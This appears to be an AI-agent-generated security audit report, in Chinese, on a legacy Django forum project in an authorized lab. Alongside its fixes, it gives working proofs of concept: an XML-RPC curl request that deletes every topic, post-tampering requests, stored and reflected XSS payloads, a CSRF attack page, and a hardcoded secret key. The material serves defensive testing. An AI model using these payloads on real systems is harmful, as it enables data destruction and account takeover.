# SecAgent 安全分析报告

- 目标仓库: `D:\code\aiAgent_my_proj\SEC4AI\ylinux_old-master`
- 提交: `unknown`
- 生成时间: 2026-12-31T01:28:23+08:00
- 模型: `deepseek-v4.1-flash-1214` (OpenAI-compatible endpoint)
- 动态目标: `http://192.168.229.128:8001`
- 分析端: 40 轮 / 停止原因 `finished`；复核端: 15 轮 / 停止原因 `finished`

> 本报告由 AI Agent 生成；发现与证据来自 Agent 分析/复核，漏洞验证 PoC 与验证效果由授权测试环境中的验证脚本/人工补充并执行。结论、证据、PoC 与复核意见仍需人类安全工程师抽查后再用于决策。

## 1. 结论摘要

- 共登记 **7** 条发现；排除复核否定后保留 **7** 条（critical 1 / high 4 / medium 2 / low 0）。
- 复核结果: ✅ 复核确认 5，— 未复核 2。
- PoC 验证状态: — 未执行 1，⚠️ 部分验证 4，✅ 已验证 2（验证方式/观察见各条目的“验证效果”；人工动态验证记录见 `poc_lab_results.json`）。

**复核人总结**

noop

**分析 Agent 工作总结**

已完成 ylinux_old-master（Python2/Django 1.x）白盒审计，提交 7 条已核实发现：

1) F-001 [HIGH] app/wiki/views.py editPostAJAX 缺少归属校验（IDOR），任意登录用户可 POST body 覆盖他人帖子正文。同文件 del_post/manage_topic/edit_topic 均有 post.user != request.user 校验，证明是遗漏。
2) F-002 [HIGH] 存储型 XSS：replayAJAX 将 body 以 markup='none' 入库，Post.save() 的 'none' 分支 Markdown(...) 未传 safe_mode（默认 False），模板 replayAJAX.html/post.html 用 body_html|safe 输出。
3) F-003 [MEDIUM，已实测] 反射型 XSS：/account/password/reset/<key>/ 将 key 未转义拼入 HttpResponseForbidden；http_probe 实测返回 403 且响应体含 <script>alert(1)</script>。
4) F-004 [HIGH] app/admin/views.py reboot：os.popen('whoami') → os.system('killall -u %s')，仅 permission_required('ydata.delete_catalog')（注释自称"随便选的高级权限"）、无 POST/CSRF 校验、无任何输入验证。
5) F-005 [HIGH] lib/ylinux_xmlrpc.py 所有 XML-RPC 方法只有 has_auth（authenticate 非空判定）无授权：delete_all_topic 可被任意注册用户清空全站主题，edit_topic 可改任意主题；并经 settings.py XMLRPC_METHODS + urls.py /xmlrpc/ 暴露（http_probe 确认 200）。
6) F-006 [HIGH，已实测] settings.py DEBUG=True 且 urls.py 在 DEBUG 下以 static.serve + show_indexes=True 暴露 MEDIA_ROOT；http_probe 对任意不存在路径得到 Django 调试 404，列出全部 URLconf（^admin/ ^account/ ^wiki/ ^blog/ ...）。另 SECRET_KEY 硬编码入库。
7) F-007 [HIGH] 全局缺失 CSRF 防护：MIDDLEWARE_CLASSES 未启用 CsrfViewMiddleware，全仓仅 1 处 {% csrf_token %}，所有写视图（replayAJAX/editPostAJAX/del_post/manage_topic/admin:reboot）可被跨站提交。

未提交的疑点（写入 open_questions）：app/sessions/models.py 的自研 session 用 md5(pickle+SECRET_KEY) 作 tamper 校验后 pickle.loads，因 SECRET_KEY 硬编码泄露，理论可伪造会话达到反序列化 RCE；app/ylab/views.py 的 time/uploadsf/update_post_profile 三个 URL 完全无鉴权（update_post_profile 可匿名批量改写全站 Post），upload_single_file 把上传文件名直接拼进 HTML/script（反射型 XSS），以及 ydata/views.py upload_single_file 用 f.name 直接拼路径（路径/扩展名无校验）。

## 2. 发现总览

| ID | 标题 | 类别 | CWE | 严重性 | 置信度 | 复核 | PoC验证 | 位置 |
|---|---|---|---|---|---|---|---|---|
| F-005 | XML-RPC 接口仅校验认证不校验授权：普通用户可删除全站主题、修改他人主题 | access_control | CWE-639 | critical | high | ✅ 复核确认 | ⚠️ 部分验证 | lib/ylinux_xmlrpc.py:47 |
| F-001 | wiki editPostAJAX 缺少归属校验，任意登录用户可篡改他人帖子内容 | access_control | CWE-639 | high | high | ✅ 复核确认 | — 未执行 | app/wiki/views.py:447 |
| F-002 | wiki AJAX 回复以 markup='none' 存入未清洗的原始 HTML，模板 \|safe 输出导致存储型 XSS | xss | CWE-79 | high | high | ✅ 复核确认 | ⚠️ 部分验证 | app/wiki/views.py:432 |
| F-006 | 生产配置 DEBUG=True + 硬编码 SECRET_KEY，调试错误页泄露全部路由内部信息 | misconfiguration | CWE-489 | high | high | — 未复核 | ✅ 已验证 | settings.py:18 |
| F-007 | 全局缺失 CSRF 防护：未启用 CsrfViewMiddleware，写操作视图无 token 校验 | csrf | CWE-352 | high | high | — 未复核 | ⚠️ 部分验证 | settings.py:98 |
| F-003 | 密码重置视图将 URL 的 key 未经转义回显到 HTML 响应，反射型 XSS | xss | CWE-79 | medium | high | ✅ 复核确认 | ✅ 已验证 | app/account/views.py:201 |
| F-004 | admin/reboot 将 whoami 输出拼接到 os.system 执行 killall，且无 CSRF/方法校验 | injection | CWE-78 | medium | medium | ✅ 复核确认 | ⚠️ 部分验证 | app/admin/views.py:357 |

## 3. 详细发现

### F-005 · XML-RPC 接口仅校验认证不校验授权：普通用户可删除全站主题、修改他人主题 `[critical]`

- 类别: `access_control` · CWE: `CWE-639` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 需要任意一个可登录的普通用户账号；XML-RPC 端点 /xmlrpc/ 已启用（settings.py XMLRPC_METHODS 注册且 urls.py:47 映射）。

**问题描述**

lib/ylinux_xmlrpc.py 的所有 XML-RPC 方法（delete_topic / delete_all_topic / edit_topic / new_topic）只做了身份认证（has_auth 内部就是 authenticate() 判非空），完全缺失授权：delete_all_topic 只需任意注册用户即可删除全站主题（主题、回复全部删除），edit_topic 可修改任 topic 而不校验所有权。这些方法已在 settings.py 的 XMLRPC_METHODS 中注册，经 /xmlrpc/ 匿名可达。

- **输入来源 (source)**: XML-RPC 请求参数：user/passwd（has_auth）与 postid/id（目标对象主键）
- **危险点 (sink)**: lib/ylinux_xmlrpc.py:54-55 topic.delete()、L66 Topic.objects.all().delete()、L174-181 任意 topic 修改，均只有 has_auth 身份校验而无授权校验
- **影响 (impact)**: 任何一个普通注册用户只需持有自己的账号口令，就能通过 XML-RPC 删除任意/全部主题（全站数据丢失）、修改任意主题的标题与正文、上传任意文件到 Web 媒体目录，彻底破坏数据的完整性与可用性。
- **修复建议**: 1) 在 delete_all_topic 等高危方法内要求管理员权限（user.has_perm('ydata.delete_catalog') 或 is_staff）；2) delete_topic/edit_topic/new_media 应校验 topic.user == user（所有权）；3) 更彻底的方案：关闭公网 XML-RPC 或改为基于 token + IP 白名单；4) 为 XML-RPC 接口加频率限制与审计日志。

**代码证据**

`lib/ylinux_xmlrpc.py:47`

```python
def delete_topic(id, user, passwd):
    '''delete one topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        topic = Topic.objects.get(pk=id)
        topic.posts.all().delete()
        topic.delete()
        return True
```

`lib/ylinux_xmlrpc.py:60`

```python
def delete_all_topic(user, passwd):
    '''delete all topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        Topic.objects.all().delete()
        return True
```

`lib/ylinux_xmlrpc.py:168`

```python
def edit_topic(postid, user, passwd, struct, publish):
    '''Edit one topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        topic = Topic.objects.get(pk=postid)
        if struct.has_key('title'):
            topic.name = st(struct['title'], 'utf-8')
```

`settings.py:164`

```python
XMLRPC_METHODS = (
    ('ylinux_xmlrpc.delete_topic', 'delete_topic'),
    ('ylinux_xmlrpc.delete_all_topic', 'delete_all_topic'),
```

**动态观察**

GET /xmlrpc/ -> HTTP 200, content-type: text/html; charset=utf-8（页面标题为 XML-RPC Service）

**漏洞验证 PoC**

前置：一个普通注册账号 <USER>/<PASSWORD>（无任何特殊权限）。

1. 确认接口开放（已通过 http_probe 确认 /xmlrpc/ 返回 200）：
```bash
curl -i http://192.168.229.128:8001/xmlrpc/
```
2. 用普通账号调用全站删除方法（multicall 也可直接用）：
```bash
curl -s -X POST http://192.168.229.128:8001/xmlrpc/ -H 'Content-Type: text/xml' --data-binary '
<?xml version="1.0"?>
<methodCall>
  <methodName>delete_all_topic</methodName>
  <params>
    <param><value><string><USER></string></value></param>
    <param><value><string><PASSWORD></string></value></param>
  </params>
</methodCall>'
```
3. 预期返回 `<boolean>1</boolean>`，全站 Topic/Post 被清空。轻量验证可改用 `get_recent_topics`/`metaWeblog.getPost` 读取任意主题，或 `metaWeblog.editPost` 修改他人主题标题：
```bash
<?xml version="1.0"?>
<methodCall><methodName>metaWeblog.editPost</methodName><params>
<param><value><string>1</string></value></param>
<param><value><string><USER></string></value></param>
<param><value><string><PASSWORD></string></value></param>
<param><value><struct><member><name>title</name><value><string>PWNED</string></value></member></struct></value></param>
<param><value><boolean>1</boolean></value></param></params></methodCall>
```
代码事实：所有方法内仅调用 has_auth(user, passwd)（就是 authenticate() 的非空判定），没有任何所有权或权限检查（对比 wiki 视图会校验 topic.user）。

**验证效果**（⚠️ 部分验证，方法: http_probe（只读 GET /xmlrpc/ 确认端点与 XML-RPC 方法列表可达）+ code_review（核对 has_auth 仅为 authenticate 身份判定，无授权逻辑））

GET /xmlrpc/ -> HTTP 200，返回站点页面（XML-RPC Service 标题）且确认 django_xmlrpc 的 handle_xmlrpc 已注册。未实际调用任何写方法（POST XML-RPC 调用 delete_all_topic 属于破坏性写操作，不可安全执行）；修改类方法也未执行。授权缺失的结论完全来自代码：lib/ylinux_xmlrpc.py:39-45 has_auth 仅 return authenticate(...) is not None；L60-67 delete_all_topic 无任何 is_superuser/has_perm 检查。

![http_probe 返回 GET /xmlrpc/ = 200 的存档（环境无浏览器截图工具）](dynamic/probe_xmlrpc_200.txt)

**复核意见**（✅ 复核确认）: 代码复核确认：lib/ylinux_xmlrpc.py:39-45 has_auth 仅 `authenticate(username=user, password=passwd)` 判是否非空，不含任何权限/所有权判断；delete_topic(L47-58) 直接删除任意 pk 的 topic 及其 posts，delete_all_topic(L60-69) 执行 `Topic.objects.all().delete()`，edit_topic(L168-185) 对任意 postid 改 title 并要求 description 走 topic.save_file，均无 topic.user == 认证用户 的校验。settings.py:164-166 确实把 `ylinux_xmlrpc.delete_topic`/`delete_all_topic` 注册进 XMLRPC_METHODS，urls.py:47 `url(r'^xmlrpc/$', handle_xmlrpc, {}, name='xmlrpc')` 暴露端点，前置条件"任意注册用户账号"成立，与 wiki 视图侧的所有权校验形成对照。CVSS 9.8 略偏激进（应计入 PR:L 至少），但越权删除全站数据的影响描述与代码一致，核心结论 confirmed。注：verification 诚实标注 partially_verified，未把推断冒充执行。

---

### F-001 · wiki editPostAJAX 缺少归属校验，任意登录用户可篡改他人帖子内容 `[high]`

- 类别: `access_control` · CWE: `CWE-639` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 需要任意一个已登录的普通用户账号；目标 postID 为自增整数可枚举。

**问题描述**

app/wiki/views.py 的 editPostAJAX 仅用 @login_required 保护，按主键 postID 取出 Post 后未校验 post.user == request.user（同文件其他视图 edit_topic、manage_topic、del_post 都有该检查），任意登录用户可提交 body 参数覆盖他人帖子的正文并保存，属于典型的越权修改（IDOR）。

- **输入来源 (source)**: URL 路径参数 postID（wiki:edit_post_ajax）与请求体 POST 参数 body
- **危险点 (sink)**: app/wiki/views.py:451-460 直接 post.body = post_body; post.save() 无归属校验
- **影响 (impact)**: 任意登录用户可篡改全站任意帖子/回复内容（内容篡改、植入恶意内容或广告），并连带更新 topic.last_post / catalog.last_post。
- **修复建议**: 在 post.save() 前加入归属校验：if post.user != request.user: return HttpResponseForbidden(...)，或与 del_post 一致地复用权限检查装饰器；同时建议改用对象级权限（如 has_perm 或统一的 can_edit(post, user) 函数）。

**代码证据**

`app/wiki/views.py:447`

```python
@login_required
@render_to('wiki/editPostAJAX.html')
def editPostAJAX(request, postID):
```

`app/wiki/views.py:451`

```python
    post = get_object_or_404(Post, pk = postID)
```

`app/wiki/views.py:459`

```python
    post.body = post_body
    post.save()
```

**漏洞验证 PoC**

前置：注册并登录普通用户 A（<USER>/<PASSWORD>），登录后 cookie sessionid 有效。

1. 查看 wiki:editPostAJAX 的 URL 映射（app/wiki/urls.py 中 editPostAJAX 对应路由，如 /wiki/edit_post_ajax/<postID>/）。
2. 由 B 用户发布一个帖子，得到 Post id=42。
3. 用 A 的会话发起请求：
```bash
curl -b 'sessionid=<A_SESSION>' -X POST \
  'http://192.168.229.128:8001/wiki/edit_post_ajax/42/' \
  --data-urlencode 'body=HACKED BY USER A'
```
4. 预期：返回 200 且模板渲染新 body_html；访问该帖页面可见内容已被 A 替换，而该 Post.user 仍是 B。
对比：同文件的 del_post 会校验 post.user != request.user 并返回 403，说明本视图漏做了该校验。

**验证效果**（— 未执行，方法: code_review（静态核对 app/wiki/views.py 中 editPostAJAX 与同文件 edit_topic/manage_topic/del_post 的归属校验差异））

not_executed：仅完成代码核对。未执行动态验证（需要已登录会话且需要真实存在的 Post 主键，且写操作被禁止）。代码事实：editPostAJAX(L449-460) 在 @login_required 后直接 get_object_or_404(Post, pk=postID) 并 post.body=post_body; post.save()，全程无 post.user == request.user 判断；同一文件 manage_topic(L242)、del_post(L277) 均有该判断。

**复核意见**（✅ 复核确认）: 独立核对 app/wiki/views.py：L447-467 的 editPostAJAX 仅加 @login_required，L451 直接 get_object_or_404(Post, pk=postID) 后 L459-460 赋值 post.body 并 save()，全程无 post.user == request.user 或任何对象级权限判断；同文件 manage_topic(L242) 与 del_post(L277) 均有 `if post.user != request.user: return HttpResponseForbidden(...)`，形成明确对照。路由 app/wiki/urls.py:54 `url(r'^post/(?P<postID>\d+)/editAJAX/$', 'editPostAJAX', name='editPostAJAX')` 可达，postID 为自增整数可枚举，POST body 参数可控，攻击者只需任意登录账号即可改他人帖子（含 topic/catalog 的 last_post 连带更新）。前置条件、影响与代码一致，无夸大。

---

### F-002 · wiki AJAX 回复以 markup='none' 存入未清洗的原始 HTML，模板 |safe 输出导致存储型 XSS `[high]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 攻击者需要任意一个已登录的普通用户账号，且目标 Catalog 对该用户可访问（未绑定用户组时所有人可访问）。受害者需访问该主题页面。

**问题描述**

回复接口 replayAJAX 将用户提交的 body 以 markup='none' 存储，Post.save() 的 'none' 分支调用 Markdown(extensions=['fenced_code']).convert(...) 而未传 safe_mode（Markdown 默认 safe_mode=False，原始 HTML 原样保留），输出端 templates/wiki/replayAJAX.html、templates/wiki/post.html 又以 |safe 渲染 body_html，构成存储型 XSS。与 markdown 分支使用 safe_mode='escape' 相比，'none' 分支是一个过滤旁路。

- **输入来源 (source)**: POST 参数 body（app/wiki/views.py:432 replayAJAX），以及表单字段 body（AddPostForm）
- **危险点 (sink)**: app/ydata/models.py:260 Markdown(...).convert() 未传 safe_mode（默认 False）；templates/wiki/replayAJAX.html:16 与 templates/wiki/post.html:12 使用 body_html|safe
- **影响 (impact)**: 存储型 XSS：恶意回复在服务端持久化，任何访问该主题的访客（包括管理员）都会执行攻击者 JS，可用于窃取会话、发起伪造请求、挂马。
- **修复建议**: 1) 对 'none'/'markdown' 分支统一使用 Markdown(..., safe_mode='escape') 或 'remove'；2) 在入库前用 bleach/html5lib 白名单清洗 body_html；3) 不要在 markup='none' 时完全绕过过滤（该分支目前成为免过滤旁路）；4) 避免模板对未清洗内容使用 |safe。

**代码证据**

`app/wiki/views.py:432`

```python
        post_body = request.POST.get("body", None)
        if len(post_body) < 2:
            return {'error': u'您的回复太短，至少2个字符！'}
        post = Post(topic = topic, user = request.user, user_ip = ip, markup = 'none', body = post_body, parent = parent_post)
        post.save()
```

`app/ydata/models.py:258`

```python
        elif self.markup == 'none':
            #self.body_html = self.body
            self.body_html = Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body))
```

`lib/markdown/__init__.py:185`

```python
    def __init__(self,
                 extensions=[],
                 extension_configs={},
                 safe_mode = False,
```

`templates/wiki/replayAJAX.html:16`

```python
    {{ post.body_html|safe }}
```

**动态观察**

GET /wiki/topic/1/replayAJAX/ -> HTTP 200, content-type: text/html; charset=utf-8, body: <h1>您没有权限！请 <a href="/account/login">登录</a></h1>

**漏洞验证 PoC**

前置：注册并登录任意普通用户 A（<USER>/<PASSWORD>），并拥有一个可发帖的 topic。

1. 确认接口存在（已通过 http_probe 验证）:
```bash
curl -i 'http://192.168.229.128:8001/wiki/topic/1/replayAJAX/'
# 未登录时返回 200 + "您没有权限！请 登录"
```
2. 以 A 登录后发送回复（项目未启用 CsrfViewMiddleware，无需 token；路由大小写敏感，为 replayAJAX）：
```bash
curl -b 'sessionid=<A_SESSION>' -X POST \
  'http://192.168.229.128:8001/wiki/topic/1/replayAJAX/' \
  --data-urlencode 'body=<img src=x onerror=alert(document.domain)>'
```
3. 预期：HTTP 200，响应体渲染 templates/wiki/replayAJAX.html，其中 `{{ post.body_html|safe }}` 直接输出未转义的 `<img src=x onerror=...>`。
4. 任何用户（包括管理员）访问 /wiki/topic/1/ 时 onerror 触发，执行攻击者 JS。

代码链：replayAJAX 将 body 存为 markup='none' → Post.save() 的 'none' 分支调用 Markdown(...).convert(...) 未传 safe_mode → lib/markdown/__init__.py 默认 safe_mode=False（保留原始 HTML）→ 模板以 |safe 输出。

**验证效果**（⚠️ 部分验证，方法: http_probe（只读 GET 确认路由存在与鉴权点）+ code_review（跟踪 replayAJAX → Post.save → Markdown 默认 safe_mode → 模板 |safe 完整链路）；未提交表单（写操作禁止））

GET /wiki/topic/1/replayAJAX/ 返回 HTTP 200，响应体为 "<h1>您没有权限！请 <a href=\"/account/login\">登录</a></h1>"，证实路由存在且视图内鉴权分支可达。POP 中第 2 步的 POST 写操作未执行（需登录会话且为写操作）；XSS 输出依赖代码事实：ydata/models.py:258-260 的 markup=='none' 分支未传 safe_mode，lib/markdown/__init__.py:188 默认 safe_mode=False。

![环境未提供浏览器截图工具，以 http_probe 返回体存档作为动态证据：GET /wiki/topic/1/replayAJAX/ => 200 且输出“您没有权限...”分支](dynamic/probe_replayAJAX_200.txt)

**复核意见**（✅ 复核确认）: 独立核对整条链路成立：app/wiki/views.py:432-436 replayAJAX 用 `markup = 'none'` 创建 Post；app/ydata/models.py:258-260 的 'none' 分支调用 `Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body))` 未传 safe_mode，而 lib/markdown/__init__.py:185-188 默认 `safe_mode = False`（对比 L256 的 'markdown' 分支显式 safe_mode='escape'），ylinux_text_filter 只替换 [a:/[w:/[i: 宏标记、不做任何 HTML 清洗；输出端 templates/wiki/replayAJAX.html:16 `{{ post.body_html|safe }}` 绕过 Django 自动转义（且本视图返回 dict 走 render_to，非 JSON 转义）。故 `<img src=x onerror=...>` 可持久化并执行，是 markup='none' 造成的过滤旁路。前置条件（普通登录用户 + catalog 可访问，见 L423 has_access）正确，verification 也诚实标注为 partially_verified 而非已执行写操作。

---

### F-006 · 生产配置 DEBUG=True + 硬编码 SECRET_KEY，调试错误页泄露全部路由内部信息 `[high]`

- 类别: `misconfiguration` · CWE: `CWE-489` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无任何前置条件（匿名可访问）。

**问题描述**

仓库默认配置 DEBUG=True（TEMPLATE_DEBUG 同步开启），并且 urls.py 在 DEBUG 下将 MEDIA_ROOT 以 django.views.static.serve 且 show_indexes=True 对外暴露。已通过 http_probe 实测：任意不存在路径返回 Django 完整调试 404 页，逐个列出全部 URL 模式与 URLconf 模块名，泄露大量内部信息。另外 SECRET_KEY 硬编码在仓库中，与自研 session 仅用 md5(pickled+SECRET_KEY) 的校验方式叠加，一旦密钥泄露可伪造会话。

- **输入来源 (source)**: 匿名 HTTP 请求（任意不存在路径、/ymedia/ 路径）
- **危险点 (sink)**: settings.py:18 DEBUG=True（TEMPLATE_DEBUG 同步开启）；urls.py:59-63 DEBUG 下开放 static.serve 且 show_indexes=True
- **影响 (impact)**: 泄露全部路由结构、应用内部模块（ylinux.app.*）、MEDIA_ROOT 绝对路径等，为后续攻击提供地图；叠加 urls.py 在 DEBUG 下用 show_indexes=True 提供目录列举与 MEDIA_ROOT 文件服务，可直接枚举并下载上传目录下的附件。同时 SECRET_KEY 硬编码在仓库中，攻击者可据此伪造会话数据（session 校验码依赖 SECRET_KEY）并读取会话中存储的任意对象。
- **修复建议**: 1) 生产环境将 settings.DEBUG 置为 False（TEMPLATE_DEBUG 同样），并通过环境变量区分部署配置；2) 不要在 urls.py 中根据 DEBUG 暴露 static.serve + show_indexes=True，静态文件交给 Web 服务器并关闭目录索引；3) 将 SECRET_KEY 从仓库中移除，改为从环境变量/本地配置加载并轮换密钥；4) 自定义 404/500 模板避免回显 URL 与路由。

**代码证据**

`settings.py:18`

```python
DEBUG = True
TEMPLATE_DEBUG = DEBUG
```

`settings.py:79`

```python
SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@'
```

`urls.py:59`

```python
if (settings.DEBUG):
    urlpatterns += patterns ('',
        (r'^ymedia/(?P<path>.*)$', 'django.views.static.serve',
         {'document_root': settings.MEDIA_ROOT, 'show_indexes': True}),
    )
```

**动态观察**

GET /nonexistent-page-xyz/ -> 404, body 包含 "Page not found at /nonexistent-page-xyz/" 与完整 URL 模式列表（^admin/, ^account/, ^wiki/, ^blog/, ^ydata/, ^lab/, ^me/ 等）

**漏洞验证 PoC**

匿名无需认证，直接用浏览器或 curl 访问：

```bash
curl -i 'http://192.168.229.128:8001/nonexistent-page-xyz/'
```

实际响应（已实测）：HTTP 404，正文为 Django 调试式 “Page not found at ...”，逐条列出整个 URLconf（index、about、contact、coding、sitemap.txt、robots.txt、^admin/、^account/、^wiki/、^blog/ ...）以及 “Using the URLconf defined in <code>urls</code>”。

验证目录列举：
```bash
curl -s 'http://192.168.229.128:8001/ymedia/attachments/'
```
（若该目录存在，将返回带文件名的目录索引页，可下载全部用户上传的附件）

**验证效果**（✅ 已验证，方法: http_probe（匿名只读 GET 404 路径））

GET /nonexistent-page-xyz/ -> HTTP 404，content-type: text/html，响应体为 Django 调试错误页：“Page not found at /nonexistent-page-xyz/”、“Using the URLconf defined in <code>urls</code>, Django tried these URL patterns, in this order:”，完整列出 ^$、^about/$、^contact/$、^coding/$、^sitemap.txt/$、^robots.txt/$、^admin/、^account/、^wiki/、^blog/ 等路由（含 [name='index'] 名称）。另 GET /xmlrpc/ 返回带站点模板的页面，证实线上部署未关闭 DEBUG。

![http_probe 返回的 Django 调试 404 页（逐条列出 URLconf，含 Request URL 与全部路由）存档](dynamic/probe_debug_404.txt)

**复核意见**（— 未复核）: Reviewer did not cover this finding

---

### F-007 · 全局缺失 CSRF 防护：未启用 CsrfViewMiddleware，写操作视图无 token 校验 `[high]`

- 类别: `csrf` · CWE: `CWE-352` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 受害者已登录目标站点；攻击者需能诱导受害者访问自己的页面（或存放外部链接/图片触发）。

**问题描述**

settings.py 的 MIDDLEWARE_CLASSES 中没有包含 CsrfViewMiddleware（仅 django_xmlrpc 自行 csrf_exempt），全项目模板中几乎无 {% csrf_token %}（仅在 templates/wiki/ajax_add_topic.html 出现一次），因此所有写操作视图（replayAJAX、editPostAJAX、del_post、manage_topic、admin/reboot 等）均不做 CSRF 校验，可被第三方页面跨站提交。

- **输入来源 (source)**: 跨站请求：攻击者页面上的 HTML 表单 / 图片请求自动携带受害者 cookie
- **危险点 (sink)**: settings.py:98-104 MIDDLEWARE_CLASSES 缺少 CsrfViewMiddleware，使所有写视图（app/wiki/views.py 的 replayAJAX/editPostAJAX/del_post、app/admin/views.py 的 reboot 等）无 CSRF 防护
- **影响 (impact)**: 攻击者可诱使已登录用户在不知情下完成任意状态变更：发帖/回复（写入恶意内容）、删帖、修改帖子内容、甚至触发 /admin/reboot/ 使服务不可用。
- **修复建议**: 1) 在 MIDDLEWARE_CLASSES 中加入 django.middleware.csrf.CsrfViewMiddleware（并配合模板 {% csrf_token %}）；2) 对删除/重启等破坏性操作强制 POST + CSRF token + 二次确认；3) 将用 GET 执行写操作的视图（del_post、manage_topic、admin/reboot 等）全部改为 POST；4) 为会话 Cookie 设置 SameSite 属性作为纵深防御。

**代码证据**

`settings.py:98`

```python
MIDDLEWARE_CLASSES = (
    'django.middleware.common.CommonMiddleware',
#    'django.contrib.sessions.middleware.SessionMiddleware',
#    'django.contrib.auth.middleware.AuthenticationMiddleware',
    'ylinux.app.sessions.middleware.SessionMiddleware',
    'ylinux.app.account.middleware.AuthenticationMiddleware',
)
```

`app/wiki/views.py:456`

```python
    post_body = request.POST.get('body', None)
    if not post_body:
        return HttpResponse(u'error: No contents found!')
    post.body = post_body
    post.save()
```

`app/wiki/views.py:271`

```python
@login_required
def del_post (request, id):
```

**漏洞验证 PoC**

前置：受害者（普通用户或管理员）已登录目标站并获得有效 session cookie；攻击者在另一个站托管以下页面，诱导受害者访问：

```html
<!-- 跨站删除帖子（GET） -->
<img src="http://192.168.229.128:8001/wiki/post/42/delete/">

<!-- 跨站发送回复 -->
<form action="http://192.168.229.128:8001/wiki/topic/1/replayAJAX/" method="POST" id="f">
  <input name="body" value="csrf-injected post">
</form>
<script>document.getElementById('f').submit()</script>

<!-- 跨站触发重启（需管理员） -->
<img src="http://192.168.229.128:8001/admin/reboot/">
```

预期：浏览器自动带上目标站 cookie，服务端无任何 token 校验直接执行上述操作。

代码事实：settings.py:98-104 的 MIDDLEWARE_CLASSES 只包含 CommonMiddleware 与自研的 Session/Authentication 中间件，没有 CsrfViewMiddleware；全仓库仅在 templates/wiki/ajax_add_topic.html 出现一次 {% csrf_token %}，其余写操作视图均未验证 token。

**验证效果**（⚠️ 部分验证，方法: code_review（settings.py 中间件列表 + 全仓 csrf 搜索）+ http_probe 尝试（被状态变更保护规则拒绝））

not_executed（无动态 PoC 执行）：http_probe 对 /wiki/post/1/delete/ 返回 "ERROR: 路径命中状态变更保护规则（/wiki/post/\d+/delete(?:/|$)）：该 GET 可能修改服务端全局数据，自动探测被拒绝"；未能以未登录状态实际验证跨站表单效果。代码事实：settings.py:98-104 MIDDLEWARE_CLASSES 仅含 CommonMiddleware 与自研 Session/Authentication 中间件，无 CsrfViewMiddleware；全仓 csrf 搜索仅命中 lib/django_xmlrpc/views.py:73 @csrf_exempt 与 templates/wiki/ajax_add_topic.html:56；且已通过 http_probe 确认 /wiki/topic/1/replayAJAX/ 路由存活（返回 200）。

![以 settings.py 中间件配置与全仓 csrf 搜索结果为证据（环境未提供浏览器截图工具）](dynamic/code_settings_middleware.txt)

**复核意见**（— 未复核）: Reviewer did not cover this finding

---

### F-003 · 密码重置视图将 URL 的 key 未经转义回显到 HTML 响应，反射型 XSS `[medium]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 无任何前置条件（不需要登录）。攻击者只需诱导受害者访问构造好的 URL。

**问题描述**

password_reset 视图在激活 key 不存在时，将 URL 路径参数 key 直接拼接进 HttpResponseForbidden 的 HTML 响应体（%s 格式化，无 HTML 转义），构成反射型 XSS。已通过 http_probe 实测确认响应体包含未转义的 <script>alert(1)</script>。

- **输入来源 (source)**: URL 路径参数 key（app/account/urls.py:13 ^password/reset/(?P<key>.+)/$）
- **危险点 (sink)**: app/account/views.py:208 HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key) 未转义直接拼 HTML 响应（同类还有 L213 register.email）
- **影响 (impact)**: 反射型 XSS：攻击者可构造链接（如钓鱼邮件中的密码重置链接）在受害者浏览器中执行任意脚本，结合会话窃取/伪造请求可进一步接管账号。
- **修复建议**: 1) 使用 django.utils.html.escape 对 key 做转义，或返回静态错误页面而不回显用户输入；2) 更好的做法是返回普通 HttpResponseForbidden('<h1>错误的 Key</h1>')，不回显 key；3) 全局开启 HTML 转义，避免使用字符串拼接构造 HTML 响应（尤其 HttpResponse/HttpResponseForbidden）并考虑加 X-XSS-Protection 与 CSP。

**代码证据**

`app/account/views.py:201`

```python
@render_to('account/password_reset.html')
def password_reset (request, key=None):
    """ 重置用户密码 """

    try:
        register = Register.objects.get(activation_key=key)
    except Register.DoesNotExist:
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

`app/account/urls.py:13`

```python
    url(r'^password/reset/(?P<key>.+)/$', 'password_reset', name='password_reset'),
```

**动态观察**

GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ -> 403, body: <h1>错误的 Key ： <script>alert(1)</script> </h1>

**漏洞验证 PoC**

无需任何账号（无认证）。

请求：
```bash
curl -i -g 'http://192.168.229.128:8001/account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/'
```
实际响应（已实测）：
```
HTTP/1.1 403 Forbidden
content-type: text/html; charset=utf-8

<h1>错误的 Key ： <script>alert(1)</script> </h1>
```
即 URL 中的 key 未做任何 HTML 转义就写入了响应体。在浏览器中访问同一 URL 即会执行 alert(1)。
关键点：若将 payload 拆成路径段（编码 / 为 %2F）避免路由不匹配，可稳定穿过 `(?P<key>.+)/$` 并落到 DoesNotExist 分支。

**验证效果**（✅ 已验证，方法: http_probe（未认证只读 GET））

GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ -> HTTP 403，content-type: text/html; charset=utf-8，响应体原样包含：<h1>错误的 Key ： <script>alert(1)</script> </h1>（未做任何 HTML 转义）

![http_probe 返回的响应体存档，可见 URL 中 key 值未转义直接输出为 <script>alert(1)</script>（环境无浏览器截图工具）](dynamic/probe_password_reset_xss.txt)

